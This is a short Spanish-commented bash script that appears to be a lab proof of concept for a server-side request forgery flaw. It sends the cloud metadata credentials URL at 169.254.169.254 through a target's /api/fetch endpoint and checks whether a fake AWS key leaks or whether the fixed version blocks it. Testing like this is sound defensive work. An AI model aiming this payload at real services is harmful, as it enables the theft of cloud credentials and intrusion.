#!/usr/bin/env bash
# V03 - SSRF (CWE-918). Alcanza el IMDS falso en 169.254.169.254.
POC_ID=V03; source "$(dirname "$0")/lib.sh"
URL="http://169.254.169.254/latest/meta-data/iam/security-credentials/fake-lab-role"
RESP="$(curl -s --get "$BASE/api/fetch" --data-urlencode "url=$URL")"
record "GET /api/fetch?url=<IMDS>" "$RESP"
LEGIT="$(curl -s --get "$BASE/api/fetch" --data-urlencode "url=http://metadata.google.invalid")"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q "AKIAFAKEFAKEFAKELAB0" && pass "credenciales (falsas) del IMDS robadas via SSRF" || fail "no se alcanzo el metadata"
else
  echo "$RESP" | grep -q "AKIAFAKEFAKEFAKELAB0" && fail "el SSRF aun alcanza el metadata"
  echo "$RESP" | grep -q "bloqueado\|rechazada" && pass "destino interno bloqueado" || fail "no se bloqueo el destino interno"
fi
